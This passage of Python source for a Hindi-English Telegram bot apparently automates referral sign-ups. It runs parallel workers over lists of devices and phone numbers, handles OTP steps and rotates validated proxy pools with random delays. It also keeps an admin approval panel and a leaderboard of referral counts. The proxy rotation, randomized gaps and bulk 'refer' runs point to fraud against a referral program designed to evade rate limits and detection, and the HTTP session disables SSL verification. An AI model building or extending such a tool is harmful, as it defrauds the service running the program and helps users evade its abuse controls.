            await send_auto_success_card(
                terminal_msg.get_bot(), session.chat_id, device, session.ref_code, label)
            # success ke baad random 1-10s gap
            gap = get_user_gap(uid)
            log.info(f"[AUTO-{uid}] success gap {gap}s")
            try:
                await asyncio.sleep(gap)
            except asyncio.CancelledError:
                raise
        elif session.next_idx < len(session.devices) and not session.cancelled:
            # fail pe chhota gap
            try:
                await asyncio.sleep(random.uniform(0.15, 0.4))
            except asyncio.CancelledError:
                raise

async def _run_auto_workers(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                             session: AutoSession, terminal_msg):
    try:
        n = min(get_user_workers(update.effective_user.id), len(session.devices))
        session.worker_tasks = [
            asyncio.create_task(_auto_worker(update.effective_user.id, session, terminal_msg),
                                 name=f"auto-{update.effective_user.id}-{i}")
            for i in range(n)
        ]
        await asyncio.gather(*session.worker_tasks, return_exceptions=True)
        session.is_running = False
        await _update_auto_terminal(terminal_msg, session, final=True)
        try:
            await terminal_msg.reply_text(
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📊 <b>FINAL RESULT</b>\n"
                f"✅ Success: <b>{session.success}</b>\n"
                f"❌ Failed: <b>{session.failed}</b>\n"
                f"📦 Total: <b>{session.total}</b>\n"
                f"━━━━━━━━━━━━━━━━━━",
                parse_mode="HTML", reply_markup=inline_main())
        except Exception: pass
    except asyncio.CancelledError:
        session.is_running = False
        raise
    finally:
        session.is_running = False
        try:
            AUTO_SESSIONS.pop(update.effective_user.id, None)
        except Exception:
            pass

async def cb_auto_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer("⏹️ Stopping…")
    uid = update.effective_user.id
    session = AUTO_SESSIONS.get(uid)
    if session:
        session.cancelled = True; session.is_running = False
        for t in list(session.worker_tasks):
            if not t.done(): t.cancel()
        try:
            await q.edit_message_text(
                _build_auto_terminal(session) + "\n\n❌ <b>CANCELLED</b>",
                parse_mode="HTML", reply_markup=None)
        except Exception: pass
    try:
        await q.message.reply_text("⏹️ Auto stopped.", reply_markup=inline_main())
    except Exception: pass

async def handle_auto_processing(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    txt = (update.message.text or "").strip()
    uid = update.effective_user.id
    live = auto_is_live(uid)

    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"):
        await handle_proxy_btn(update, ctx)
        raise ApplicationHandlerStop

    if txt in ("🎯 Yoga", "📱 MANUAL", "MANUAL"):
        if live:
            await update.message.reply_text(
                "⚠️ <b>Auto running</b>\n\n❌ Stop Auto ya /cancel karo.",
                parse_mode="HTML", reply_markup=kb_cancel())
            raise ApplicationHandlerStop
        clear_auto_session(uid)
        return await start_yoga_flow(update, ctx)

    if txt in ("🔥 Auto", "🔥 AUTO", "AUTO"):
        if live:
            await update.message.reply_text(
                "⚠️ <b>Auto already running</b>\n\n/cancel se stop karo.",
                parse_mode="HTML", reply_markup=kb_cancel())
            raise ApplicationHandlerStop
        clear_auto_session(uid)
        return await start_auto_flow(update, ctx)

    if not live:
        clear_auto_session(uid)
        await update.message.reply_text(
            "✅ Previous auto finished.\n\n🔥 Auto dubara dabao ya /start.",
            parse_mode="HTML", reply_markup=reply_kb())
        return ConversationHandler.END

    raise ApplicationHandlerStop


async def cb_add_bulk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    await q.edit_message_text(
        "➕ <b>Add Bulk Proxies</b>\n\n"
        "Ek line me ek proxy bhejo. Supported:\n\n"
        "<code>host:port</code>\n"
        "<code>host:port:user:pass</code>\n"
        "<code>user:pass@host:port</code>\n"
        "<code>http://user:pass@host:port</code>\n"
        "<code>socks5://user:pass@host:port</code>\n\n"
        "Har proxy pehle <b>validate</b> hoga — sirf working save honge.\n\n"
        "/cancel to abort",
        parse_mode="HTML")
    return ADDING_PROXIES

async def handle_proxies_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"): await handle_proxy_btn(update, ctx); raise ApplicationHandlerStop
    if txt in ("🎯 Yoga", "🔥 Auto", "🔥 AUTO", "📱 MANUAL", "MANUAL", "AUTO", "🎯 REFER", "REFER"):
        await update.message.reply_text("⚠️ <b>Proxy add ho raha hai</b>\n\nList bhejo (or /cancel).",
                                         parse_mode="HTML", reply_markup=kb_cancel()); raise ApplicationHandlerStop

    lines = [l.strip() for l in txt.splitlines() if l.strip()]
    if not lines:
        await update.message.reply_text("❌ Empty list. Try again or /cancel"); return ADDING_PROXIES

    parsed, parse_fail = [], 0
    for line in lines:
        p = parse_proxy_line(line)
        if p: parsed.append(p)
        else: parse_fail += 1
    if not parsed:
        await update.message.reply_text(
            f"❌ No valid proxies in {len(lines)} lines.\nCheck format & retry, or /cancel.")
        return ADDING_PROXIES

    status = await update.message.reply_text(
        f"🔎 Validating <b>{len(parsed)}</b> proxies...\n<i>(~{max(1, len(parsed)//20)}s)</i>",
        parse_mode="HTML")
    sem = asyncio.Semaphore(20)
    async def check(p):
        async with sem: return p, await validate_proxy(p[0], p[1])
    results = await asyncio.gather(*(check(p) for p in parsed))

    working = added = 0
    for (url, auth), ip in results:
        if ip:
            working += 1
            if get_pool(update.effective_user.id).add(url, auth): added += 1
    save_user_proxies(update.effective_user.id)

    await status.edit_text(
        f"✅ <b>Bulk Add Complete</b>\n\n"
        f"📥 Parsed: <b>{len(parsed)}</b>\n"
        f"✅ Working: <b>{working}</b>\n"
        f"➕ Newly added: <b>{added}</b>\n"
        f"❌ Failed: <b>{len(parsed) - working}</b>\n"
        f"⚠️ Parse errors: <b>{parse_fail}</b>\n\n"
        f"📦 Pool size: <b>{len(get_pool(update.effective_user.id).items)}</b>",
        parse_mode="HTML", reply_markup=inline_main())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════
# REF CODE HANDLERS
# ══════════════════════════════════════════════════════════════════════

async def start_workers_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("⛔ Access denied / pending.")
        return ConversationHandler.END
    cur = get_user_workers(update.effective_user.id)
    await update.message.reply_text(
        f"⚙️ <b>{B('WORKERS')}</b>\n\n"
        f"Current: <b>{cur}</b>\n"
        f"Range: <b>1 – 5</b>\n\n"
        f"Kitne parallel workers? (1-5 number bhejo)",
        parse_mode="HTML",
        reply_markup=kb_cancel(),
    )
    return SETTING_WORKERS


async def handle_workers_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 PROXY", "🌐 Proxies", "PROXY", "🔥 AUTO", "AUTO", "📱 MANUAL", "MANUAL", "🎯 REFER", "REFER", "⚙️ WORKERS", "⏱ GAP"):
        await update.message.reply_text("⚠️ Pehle worker number (1-5) bhejo ya /cancel.", reply_markup=kb_cancel())
        return SETTING_WORKERS
    try:
        n = int(txt)
    except Exception:
        await update.message.reply_text("❌ Sirf number 1 se 5.", reply_markup=kb_cancel())
        return SETTING_WORKERS
    if n < 1 or n > 5:
        await update.message.reply_text("❌ Range 1–5 only.", reply_markup=kb_cancel())
        return SETTING_WORKERS
    set_user_cfg(update.effective_user.id, workers=n)
    await update.message.reply_text(
        f"✅ Workers set: <b>{n}</b>\nAb AUTO me {n} parallel chalenge.",
        parse_mode="HTML",
        reply_markup=reply_kb(),
    )
    return ConversationHandler.END


async def start_gap_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("⛔ Access denied / pending.")
        return ConversationHandler.END
    cur = get_user_gap(update.effective_user.id)
    await update.message.reply_text(
        f"⏱ <b>{B('GAP TIME')}</b>\n\n"
        f"Current: <b>{cur}s</b>\n"
        f"Range: <b>1 – 30</b> seconds\n\n"
        f"Success ke baad kitna wait? (number bhejo)",
        parse_mode="HTML",
        reply_markup=kb_cancel(),
    )
    return SETTING_GAP


async def handle_gap_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 PROXY", "🌐 Proxies", "PROXY", "🔥 AUTO", "AUTO", "📱 MANUAL", "MANUAL", "🎯 REFER", "REFER", "⚙️ WORKERS", "⏱ GAP"):
        await update.message.reply_text("⚠️ Pehle gap seconds bhejo ya /cancel.", reply_markup=kb_cancel())
        return SETTING_GAP
    try:
        n = int(txt)
    except Exception:
        await update.message.reply_text("❌ Sirf number 1–30.", reply_markup=kb_cancel())
        return SETTING_GAP
    if n < 1 or n > 30:
        await update.message.reply_text("❌ Range 1–30 sec.", reply_markup=kb_cancel())
        return SETTING_GAP
    set_user_cfg(update.effective_user.id, gap=n)
    await update.message.reply_text(
        f"✅ Gap set: <b>{n}s</b>\nHar success ke baad {n}s wait.",
        parse_mode="HTML",
        reply_markup=reply_kb(),
    )
    return ConversationHandler.END


async def start_ref_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Keyboard 🎯 REFER → set ref code."""
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("⛔ Access denied / pending approval.")
        return ConversationHandler.END
    cur = get_user_ref(str(update.effective_user.id))
    await update.message.reply_text(
        f"💾 <b>{B('SET REF CODE')}</b>\n\n"
        f"Current: <code>{cur}</code>\n\n"
        f"Naya ref code type karo (or /cancel):",
        parse_mode="HTML",
        reply_markup=kb_cancel(),
    )
    return SETTING_REF


async def cb_set_ref_prompt(update: Update, ctx: ContextTypes.DEFAULT_TYPE):

    q = update.callback_query; await q.answer()
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    cur = get_user_ref(str(update.effective_user.id))
    await q.edit_message_text(
        f"💾 <b>Set Your Ref Code</b>\n\nCurrent: <code>{cur}</code>\n\n"
        f"New ref code type karo (or /cancel):", parse_mode="HTML")
    return SETTING_REF

async def handle_ref_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id): return ConversationHandler.END
    txt = (update.message.text or "").strip()
    if txt in ("🌐 Proxies", "🌐 PROXY", "PROXY"): await handle_proxy_btn(update, ctx); raise ApplicationHandlerStop
    if txt in ("🎯 Yoga", "🔥 Auto", "🔥 AUTO", "📱 MANUAL", "MANUAL", "AUTO", "🎯 REFER", "REFER"):
        await update.message.reply_text("⚠️ <b>Ref code set ho raha hai</b>\n\nCode bhejo (or /cancel).",
                                         parse_mode="HTML", reply_markup=kb_cancel()); raise ApplicationHandlerStop
    ref = txt
    if not ref or len(ref) > 100 or " " in ref:
        await update.message.reply_text("❌ Invalid (no spaces, max 100). Retry or /cancel:"); return SETTING_REF
    uid = str(update.effective_user.id)
    if uid not in user_configs: user_configs[uid] = {}
    user_configs[uid]["ref_code"] = ref
    save_config()
    await update.message.reply_text(
        f"✅ <b>Ref Code Saved</b>\n\n<code>{ref}</code>\n\nAb har refer me ye use hoga.",
        parse_mode="HTML", reply_markup=inline_main())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════
# OTHER CALLBACKS
# ══════════════════════════════════════════════════════════════════════
async def cb_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    if not is_allowed(update.effective_user.id): return
    uid = str(update.effective_user.id)
    ref = get_user_ref(uid)
    pool = get_pool(update.effective_user.id); good = pool.count_good(); total = len(pool.items)
    active_auto = sum(1 for s in AUTO_SESSIONS.values() if s.is_running)
    await q.edit_message_text(
        f"📊 <b>Stats</b>\n\n💾 Ref: <code>{ref}</code>\n"
        f"🌐 Proxies: <b>{good}/{total}</b>\n"
        f"❌ Bad (cooldown): <b>{len(get_pool(update.effective_user.id).bad)}</b>\n"
        f"👥 Active Auto: <b>{active_auto}/{MAX_CONCURRENT_AUTO_USERS}</b>\n"
        f"⏱️ Refer Gap: <b>{REFER_GAP_SECONDS}s</b>",
        parse_mode="HTML", reply_markup=inline_main())

async def cb_check_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    if not is_allowed(update.effective_user.id): return
    pool = get_pool(update.effective_user.id)
    if not pool.items:
        await q.edit_message_text("🌐 No proxies. Tap 🌐 Proxies to add.", reply_markup=inline_main()); return
    await q.edit_message_text(f"🔎 Checking {len(pool.items)} proxies...")
    sem = asyncio.Semaphore(20)
    async def check(p):
        async with sem: return p, await validate_proxy(p[0], p[1], timeout=10)
    results = await asyncio.gather(*(check(p) for p in pool.items))
    working = sum(1 for _, ip in results if ip)
    pool.bad = {p[0]: time.time() + PROXY_COOLDOWN for p, ip in results if not ip}
    lines = [f"✅ <b>{working}/{len(results)} working</b>\n"]
    for (url, _), ip in results[:15]:
        lines.append(f"{'✅' if ip else '❌'} {url}" + (f" → <code>{ip}</code>" if ip else ""))
    if len(results) > 15: lines.append(f"\n<i>... +{len(results)-15} more</i>")
    await q.edit_message_text("\n".join(lines), parse_mode="HTML", reply_markup=inline_main())

async def cb_clear_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    try:
        await q.answer("Clearing…")
    except Exception:
        pass
    if not is_allowed(update.effective_user.id):
        return
    uid = update.effective_user.id
    pool = get_pool(uid)
    pool.clear()
    pool.bad.clear()
    try:
        save_user_proxies(uid)
    except Exception as e:
        log.warning(f"clear proxy save: {e}")
    # also delete file for certainty
    try:
        p = _user_proxy_path(uid)
        if os.path.exists(p):
            os.remove(p)
    except Exception:
        pass
    try:
        await q.edit_message_text(
            "🗑 <b>Proxies cleared</b> (aapke only).",
            parse_mode="HTML",
            reply_markup=inline_proxy(),
        )
    except Exception:
        try:
            await q.message.reply_text("🗑 Proxies cleared.", reply_markup=reply_kb())
        except Exception:
            pass

async def cb_go_home(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    if not is_allowed(update.effective_user.id): return
    uid = str(update.effective_user.id)
    ref = get_user_ref(uid); pool = get_pool(update.effective_user.id); good = pool.count_good(); total = len(pool.items)
    await q.edit_message_text(
        f"🏠 <b>Main Menu</b>\n\n💾 Ref: <code>{ref}</code>\n🌐 Proxies: <b>{good}/{total}</b>",
        parse_mode="HTML", reply_markup=inline_main())

# ══════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════
# ══════════════════════════════════════════════════════════════════════
# ADMIN + LEADERBOARD + APPROVAL
# ══════════════════════════════════════════════════════════════════════
async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global BOT_ENABLED
    uid = update.effective_user.id if update.effective_user else 0
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    auth = _load_auth()
    pending = auth.get("pending") or {}
    approved = auth.get("approved") or []
    stats = _load_ref_stats()
    total_refs = sum(int(v.get("refs") or 0) for v in stats.values())
    args = ctx.args or []
    if args:
        cmd = args[0].lower()
        if cmd in ("on", "off"):
            BOT_ENABLED = (cmd == "on")
            await update.message.reply_text(f"Bot → {'ON ✅' if BOT_ENABLED else 'OFF ⏸'}")
            return
        if cmd == "approve" and len(args) > 1:
            approve_user(int(args[1]))
            await update.message.reply_text(f"✅ Approved <code>{args[1]}</code>", parse_mode="HTML")
            try:
                await ctx.bot.send_message(int(args[1]), "✅ Aap approve ho gaye! /start karo.")
            except Exception:
                pass
            return
        if cmd in ("revoke", "remove") and len(args) > 1:
            revoke_user(int(args[1]))
            await update.message.reply_text(f"🗑 Revoked <code>{args[1]}</code>", parse_mode="HTML")
            return
        if cmd == "pending":
            if not pending:
                await update.message.reply_text("No pending.")
                return
            lines = ["⏳ <b>Pending</b>"]
            for su, info in list(pending.items())[:30]:
                lines.append(f"• <code>{su}</code> {info.get('name','')} @{info.get('username','')}")
            await update.message.reply_text("\n".join(lines), parse_mode="HTML")
            return
        if cmd == "approved":
            lines = ["✅ <b>Approved</b>"] + [f"• <code>{x}</code>" for x in approved[:40]]
            await update.message.reply_text("\n".join(lines) or "None", parse_mode="HTML")
            return

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🟢 ON" if not BOT_ENABLED else "🔴 OFF", callback_data="adm:toggle")],
        [InlineKeyboardButton("⏳ Pending list", callback_data="adm:pending"),
         InlineKeyboardButton("✅ Approved list", callback_data="adm:approved")],
        [InlineKeyboardButton("📊 Bot stats", callback_data="adm:stats"),
         InlineKeyboardButton("🏆 Leaderboard", callback_data="leaderboard")],
    ])
    await update.message.reply_text(
        f"🛠 <b>{B('ADMIN PANEL')}</b>\n"
        f"Bot: <b>{'ON ✅' if BOT_ENABLED else 'OFF ⏸'}</b>\n"
        f"Pending: <b>{len(pending)}</b>\n"
        f"Approved: <b>{len(approved)}</b>\n"
        f"Total refers: <b>{total_refs}</b>\n"
        f"Users tracked: <b>{len(stats)}</b>\n\n"
        f"<code>/admin on|off</code>\n"
        f"<code>/admin approve UID</code>\n"
        f"<code>/admin revoke UID</code>\n"
        f"<code>/admin pending</code>",
        parse_mode="HTML",
        reply_markup=kb,
    )


async def cb_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global BOT_ENABLED
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id if q.from_user else 0
    if not is_admin(uid):
        await q.edit_message_text("⛔ Admin only.")
        return
    data = q.data or ""
    if data == "adm:toggle":
        BOT_ENABLED = not BOT_ENABLED
        await q.edit_message_text(f"Bot → {'ON ✅' if BOT_ENABLED else 'OFF ⏸'}")
        return
    if data == "adm:pending":
        auth = _load_auth()
        pending = auth.get("pending") or {}
        if not pending:
            await q.edit_message_text("No pending requests.")
            return
        rows = []
        for su, info in list(pending.items())[:20]:
            rows.append([
                InlineKeyboardButton(f"✅ {su}", callback_data=f"appr:{su}"),
                InlineKeyboardButton("❌", callback_data=f"rej:{su}"),
            ])
        await q.edit_message_text(
            "⏳ <b>Pending</b> — Approve / Reject:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return
    if data == "adm:approved":
        auth = _load_auth()
        approved = auth.get("approved") or []
        rows = []
        for su in approved[:25]:
            rows.append([InlineKeyboardButton(f"🗑 Revoke {su}", callback_data=f"rev:{su}")])
        await q.edit_message_text(
            f"✅ Approved ({len(approved)}):",
            reply_markup=InlineKeyboardMarkup(rows) if rows else None,
        )
        return
    if data == "adm:stats":
        stats = _load_ref_stats()
        total_refs = sum(int(v.get("refs") or 0) for v in stats.values())
        auth = _load_auth()
        await q.edit_message_text(
            f"📊 <b>BOT STATS</b>\n"
            f"Bot: {'ON' if BOT_ENABLED else 'OFF'}\n"
            f"Approved users: {len(auth.get('approved') or [])}\n"
            f"Pending: {len(auth.get('pending') or {})}\n"
            f"Total refers: {total_refs}\n"
            f"Success phones saved: {len(_success_phones)}\n"
            f"Active auto: {sum(1 for s in AUTO_SESSIONS.values() if s.is_running)}",
            parse_mode="HTML",
        )


async def cb_approval(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        return
    data = q.data or ""
    if data.startswith("appr:"):
        tid = data.split(":", 1)[1]
        approve_user(int(tid))
        await q.edit_message_text(f"✅ Approved <code>{tid}</code>", parse_mode="HTML")
        try:
            await ctx.bot.send_message(int(tid), "✅ Access approved! Ab /start karo.")
        except Exception:
            pass
    elif data.startswith("rej:"):
        tid = data.split(":", 1)[1]
        d = _load_auth()
        d.get("pending", {}).pop(str(tid), None)
        _save_auth(d)
        await q.edit_message_text(f"❌ Rejected <code>{tid}</code>", parse_mode="HTML")
        try:
            await ctx.bot.send_message(int(tid), "❌ Access request reject ho gaya.")
        except Exception:
            pass
    elif data.startswith("rev:"):
        tid = data.split(":", 1)[1]
        revoke_user(int(tid))
        await q.edit_message_text(f"🗑 Revoked <code>{tid}</code>", parse_mode="HTML")
        try:
            await ctx.bot.send_message(int(tid), "⚠️ Aapka access remove kar diya gaya.")
        except Exception:
            pass


async def cb_leaderboard(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not is_allowed(q.from_user.id) and not is_admin(q.from_user.id):
        await q.edit_message_text("⛔ Not approved.")
        return
    rows = leaderboard(20)
    if not rows:
        await q.edit_message_text("🏆 Leaderboard empty — abhi koi refer nahi.")
        return
    lines = ["🏆 <b>LEADERBOARD</b>\n"]
    medals = ["🥇", "🥈", "🥉"]
    for i, (refs, uid, name, uname) in enumerate(rows):
        med = medals[i] if i < 3 else f"{i+1}."
        label = name or uname or uid
        if uname:
            label = f"{name or uname} (@{uname})" if name else f"@{uname}"
        lines.append(f"{med} <b>{label}</b> — <code>{refs}</code> refers · <code>{uid}</code>")
    await q.edit_message_text("\n".join(lines), parse_mode="HTML", reply_markup=inline_main())


def main():
    global _http_session
    load_config()
    load_saved_proxies()
    load_success_phones()
    log.info("Config loaded | per-user proxy pools enabled")

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .connect_timeout(30.0)
        .read_timeout(30.0)
        .write_timeout(30.0)
        .pool_timeout(30.0)
        .build()
    )

    conv = ConversationHandler(
        entry_points=[
            MessageHandler(filters.Text(["🎯 Yoga", "📱 MANUAL", "MANUAL"]), start_yoga_flow),
            MessageHandler(filters.Text(["🎯 REFER", "REFER"]), start_ref_flow),
            MessageHandler(filters.Text(["⚙️ WORKERS", "WORKERS"]), start_workers_flow),
            MessageHandler(filters.Text(["⏱ GAP", "GAP"]), start_gap_flow),
            MessageHandler(filters.Text(["🔥 Auto", "🔥 AUTO", "AUTO"]), start_auto_flow),
            CallbackQueryHandler(cb_add_bulk, pattern="^add_bulk_proxies$"),
            CallbackQueryHandler(cb_set_ref_prompt, pattern="^set_ref$"),
        ],
        states={
            ASKING_PHONE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_phone),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            ASKING_OTP: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_otp),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            ADDING_PROXIES: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_proxies_input),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            SETTING_REF: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_ref_input),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            SETTING_WORKERS: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_workers_input),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            SETTING_GAP: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_gap_input),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            FIREBASE_INPUT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_firebase_input),
                CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            ],
            FIREBASE_PROCESSING: [
                CallbackQueryHandler(cb_auto_cancel, pattern="^auto_cancel$"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_auto_processing),
            ],
        },
        fallbacks=[
            CommandHandler("cancel", cmd_cancel),
            CommandHandler("start", cmd_start),
            CallbackQueryHandler(cb_cancel, pattern="^cancel$"),
            CallbackQueryHandler(cb_auto_cancel, pattern="^auto_cancel$"),
            CallbackQueryHandler(cb_stats, pattern="^stats$"),
            CallbackQueryHandler(cb_check_proxies, pattern="^check_proxies$"),
            CallbackQueryHandler(cb_clear_proxies, pattern="^clear_proxies$"),
            CallbackQueryHandler(cb_go_home, pattern="^go_home$"),
            CallbackQueryHandler(cb_add_bulk, pattern="^add_bulk_proxies$"),
            CallbackQueryHandler(cb_set_ref_prompt, pattern="^set_ref$"),
        ],
        allow_reentry=True,
        per_user=True,
        per_chat=True,
        conversation_timeout=1800,
    )

    app.add_handler(conv)
    app.add_handler(MessageHandler(filters.Text(["🌐 Proxies", "🌐 PROXY", "PROXY"]), handle_proxy_btn))
    app.add_handler(MessageHandler(filters.Text(["🎯 Yoga", "📱 MANUAL", "MANUAL"]), start_yoga_flow))
    app.add_handler(MessageHandler(filters.Text(["🔥 Auto", "🔥 AUTO", "AUTO"]), start_auto_flow))
    app.add_handler(MessageHandler(filters.Text(["🎯 REFER", "REFER"]), start_ref_flow))
    app.add_handler(MessageHandler(filters.Text(["⚙️ WORKERS", "WORKERS"]), start_workers_flow))
    app.add_handler(MessageHandler(filters.Text(["⏱ GAP", "GAP"]), start_gap_flow))
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CallbackQueryHandler(cb_admin, pattern=r"^adm:"))
    app.add_handler(CallbackQueryHandler(cb_approval, pattern=r"^(appr|rej|rev):"))
    app.add_handler(CallbackQueryHandler(cb_leaderboard, pattern=r"^leaderboard$"))


    async def post_init(application):
        global _http_session
        connector = aiohttp.TCPConnector(force_close=True, ssl=False)
        _http_session = aiohttp.ClientSession(trust_env=False, connector=connector)

    async def post_shutdown(application):
        global _http_session
        if _http_session and not _http_session.closed:
            await _http_session.close()

    app.post_init = post_init
    app.post_shutdown = post_shutdown

    log.info(f"Bot starting | Users: {ALLOWED_USERS} | Max Concurrent Auto: {MAX_CONCURRENT_AUTO_USERS} | Gap: {REFER_GAP_SECONDS}s")
    app.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    while True:
        try: main()
        except KeyboardInterrupt: break
        except Exception as e:
            log.error(f"Crash: {e} — restarting in 5s...")
            time.sleep(5)
